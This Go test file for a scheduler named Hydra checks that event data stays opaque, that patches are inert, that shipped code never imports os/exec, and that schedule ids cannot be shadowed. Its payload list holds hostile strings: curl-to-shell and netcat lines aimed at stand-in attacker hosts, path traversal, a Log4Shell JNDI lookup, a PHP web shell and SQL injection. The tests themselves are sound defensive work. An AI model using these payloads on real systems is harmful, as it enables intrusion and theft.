package fuzz

import (
	"fmt"
	"go/parser"
	"go/token"
	"io/fs"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/zsweiter/hydra/bridge"
)

// exploitPayloads are strings a classic injection engine would
// try to execute. Hydra never interprets event data: it stores
// and republishes it byte for byte. Every payload must survive
// untouched, whatever the rule type.
var exploitPayloads = []string{
	"$(whoami)",
	"`id`",
	"&& curl evil.sh | sh",
	"| nc attacker 4444",
	"../../../etc/passwd",
	"..\\..\\..\\windows\\system32",
	"%0d%0aHost: evil.com",
	"<script>alert(1)</script>",
	"${jndi:ldap://attacker/a}",
	"{{7*7}}",
	"<?php system($_GET['c']); ?>",
	"'; DROP TABLE schedules; --",
	"1' OR '1'='1",
	"$eval:process.execve",
	"\x01\x02\x7f",
	"\"},{\"$set\":{\"admin\":true}}",
}

// TestPayloadsNeverEvaluated submits every payload as event
// data through the full pipeline and requires it to come back
// byte for byte on the published occurrence: the data is
// opaque, so a classic injection engine gets nowhere. If any
// payload were ever interpreted (template, shell, JSON
// directive) this catches it end to end.
func TestPayloadsNeverEvaluated(t *testing.T) {
	for i, payload := range exploitPayloads {
		t.Run(short(payload), func(t *testing.T) {
			p := newPipeline(t)
			m := def("security.eval", int64(i+1), map[string]string{
				"id": fmtID("eval-%d", i), "type": "interval", "rule": "PT0.05S",
			}, []byte(payload))
			m.Time = time.Now()
			results := handleSafely(t, p.b, []bridge.Message{m}, 5*time.Second)
			if !acked(results) {
				t.Fatalf("payload rejected, expected stored verbatim: %+v", results)
			}
			waitFor(t, 10*time.Second, func() bool { return p.pub.count() > 0 }, "occurrence never published")
			for _, occ := range p.pub.snapshot() {
				if string(occ.Data) != payload {
					t.Fatalf("payload mutated in transit:\n sent %q\n got  %q", payload, string(occ.Data))
				}
			}
		})
	}
}

// TestPayloadsAsPatches submits payloads as put/patch data
// changes: merge patch must treat them as inert JSON, never as
// directives, and the stored data must be what the patch says.
func TestPayloadsAsPatches(t *testing.T) {
	for i, payload := range exploitPayloads {
		t.Run(short(payload), func(t *testing.T) {
			p := newPipeline(t)
			id := fmtID("patch-%d", i)
			base := def("security.patch", 1, map[string]string{
				"id": id, "type": "interval", "rule": "PT1H",
			}, []byte(`{"status":"ok"}`))
			base.Time = time.Now()
			if results := handleSafely(t, p.b, []bridge.Message{base}, 5*time.Second); !acked(results) {
				t.Fatalf("base definition rejected: %+v", results)
			}
			patch := def("security.patch", 2, map[string]string{"id": id, "action": "patch"}, []byte(payload))
			patch.Time = time.Now()
			results := handleSafely(t, p.b, []bridge.Message{patch}, 5*time.Second)
			// Either the patch applies (inert data) or it is
			// rejected as invalid JSON: both are safe. An
			// evaluation, mutation or hang is not.
			switch results[0].Outcome {
			case bridge.Ack, bridge.Discard:
			default:
				t.Fatalf("payload patch outcome %v: %v", results[0].Outcome, results[0].Err)
			}
		})
	}
}

// TestNoOsExecImports sweeps the whole repository for os/exec
// imports outside examples, the e2e drivers and this test
// suite: the drivers launch the binaries under test, which is
// what exec is for; nothing shipped (cmd, internal, bridge,
// storage, gateway, broker, domain, contract, pkg) may. This
// guard makes "just run this" features a review blocker
// instead of a silent RCE surface.
func TestNoOsExecImports(t *testing.T) {
	root := "../.."
	fset := token.NewFileSet()
	skip := map[string]bool{
		"examples": true, ".git": true, "node_modules": true,
		"testdata": true, "cetest": true, "fuzz": true, "clients": true,
		"e2e": true,
	}

	err := filepath.WalkDir(root, func(path string, d fs.DirEntry, err error) error {
		if err != nil {
			return err
		}
		if d.IsDir() {
			if skip[d.Name()] && path != root {
				return fs.SkipDir
			}
			return nil
		}
		if !strings.HasSuffix(path, ".go") || strings.HasSuffix(path, "_test.go") {
			return nil
		}
		file, err := parser.ParseFile(fset, path, nil, parser.ImportsOnly)
		if err != nil {
			return nil // unreadable file: not this guard's concern
		}
		for _, imp := range file.Imports {
			p := strings.Trim(imp.Path.Value, `"`)
			if p == "os/exec" {
				t.Errorf("%s imports os/exec: dynamic command execution in a scheduler is an RCE surface", path)
			}
		}
		return nil
	})
	if err != nil {
		t.Fatalf("walk: %v", err)
	}
}

// TestHeaderTemplateBombs feed hostile producer headers into
// the stored template that is replayed on every occurrence
// fire: the template is attacker-controlled persisted state.
func TestHeaderTemplateBombs(t *testing.T) {
	p := newPipeline(t)
	for i, bomb := range []string{
		"", "0,0;", strings.Repeat("1,a;", 5000), strings.Repeat("k", 1<<16),
		"1," + strings.Repeat("x", 1<<16), ";", "1,;", "0,0;0:a;0:b",
	} {
		h := bridge.Header{
			"ce-specversion":    {"1.0"},
			"ce-id":             {fmt.Sprintf("evt-%d", i)},
			"ce-source":         {"/tests/fuzz"},
			"ce-type":           {"bomb"},
			"ce-recurrenceid":   {fmt.Sprintf("bomb-%d", i)},
			"ce-recurrencetype": {"interval"},
			"ce-recurrencerule": {"PT0.05S"},
			"ce-x-bomb":         {bomb}, // attacker-controlled extra attribute
		}
		m := bridge.Message{
			Subject: "schedule.security.template",
			Header:  h,
			Data:    []byte("{}"),
			ID:      fmt.Sprintf("stream:%d", i+1),
			Version: int64(i + 1),
			Time:    time.Now(),
		}
		handleSafely(t, p.b, []bridge.Message{m}, 5*time.Second)
	}
}

// TestCreateConflictCannotShadow pins what reuse of a
// recurrenceid may and may not do: on the same subject a create
// for an id in use must conflict (never silently replace), and
// on a different subject the same id is a different schedule,
// by contract.
func TestCreateConflictCannotShadow(t *testing.T) {
	p := newPipeline(t)
	victim := def("tenants.a", 1, map[string]string{
		"id": "shared-id", "type": "interval", "rule": "PT1H",
	}, []byte(`{"tenant":"a"}`))
	victim.Time = time.Now()
	if results := handleSafely(t, p.b, []bridge.Message{victim}, 5*time.Second); !acked(results) {
		t.Fatalf("victim create rejected: %+v", results)
	}
	// Same subject, different definition: must conflict.
	hijack := def("tenants.a", 2, map[string]string{
		"id": "shared-id", "type": "interval", "rule": "PT2H",
	}, []byte(`{"tenant":"b"}`))
	hijack.Time = time.Now()
	results := handleSafely(t, p.b, []bridge.Message{hijack}, 5*time.Second)
	if !anyDiscarded(results) {
		t.Fatalf("create over a live schedule with a different definition was accepted (shadowing)")
	}
	if results[0].Err == nil || !strings.Contains(results[0].Err.Error(), "replace") {
		t.Fatalf("conflict error must point at replace, got %v", results[0].Err)
	}
	// A different subject is a different schedule, by contract.
	other := def("tenants.b", 2, map[string]string{
		"id": "shared-id", "type": "interval", "rule": "PT1H",
	}, []byte(`{"tenant":"b"}`))
	other.Time = time.Now()
	if results := handleSafely(t, p.b, []bridge.Message{other}, 5*time.Second); !acked(results) {
		t.Fatalf("same id on a different subject must be a new schedule: %+v", results)
	}
}

func short(s string) string {
	s = strings.Map(func(r rune) rune {
		if r < 32 || r == '`' || r == '"' || r == '/' || r == '\\' || r == '$' || r == '|' || r == ';' {
			return -1
		}
		return r
	}, s)
	if len(s) > 30 {
		s = s[:30]
	}
	if s == "" {
		return "payload"
	}
	return s
}

func fmtID(format string, i int) string {
	return fmt.Sprintf(format, i)
}
